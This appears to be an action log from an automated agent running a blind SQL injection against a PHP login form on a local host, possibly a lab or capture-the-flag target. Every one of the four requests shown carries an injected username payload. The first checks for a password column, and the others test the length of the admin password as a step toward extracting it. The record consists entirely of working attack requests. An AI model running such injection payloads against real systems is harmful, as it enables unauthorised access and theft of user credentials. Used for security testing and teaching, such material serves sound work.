# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"probe_pwd_col","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT COUNT(password) FROM users WHERE username='admin')=1 -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"探测 users.password 列存在","tool_name":"do_http_request"},{"identifier":"pwd_len_gt10","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT LENGTH(password) FROM users WHERE username='admin')\u003e10 -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"密码长度是否 \u003e10","tool_name":"do_http_request"},{"identifier":"pwd_len_gt20","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT LENGTH(password) FROM users WHERE username='admin')\u003e20 -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"密码长度是否 \u003e20","tool_name":"do_http_request"},{"identifier":"pwd_len_gt32","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT LENGTH(password) FROM users WHERE username='admin')\u003e32 -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"密码长度是否 \u003e32","tool_name":"do_http_request"}],"identifier":"extract_pwd_metadata"}
```

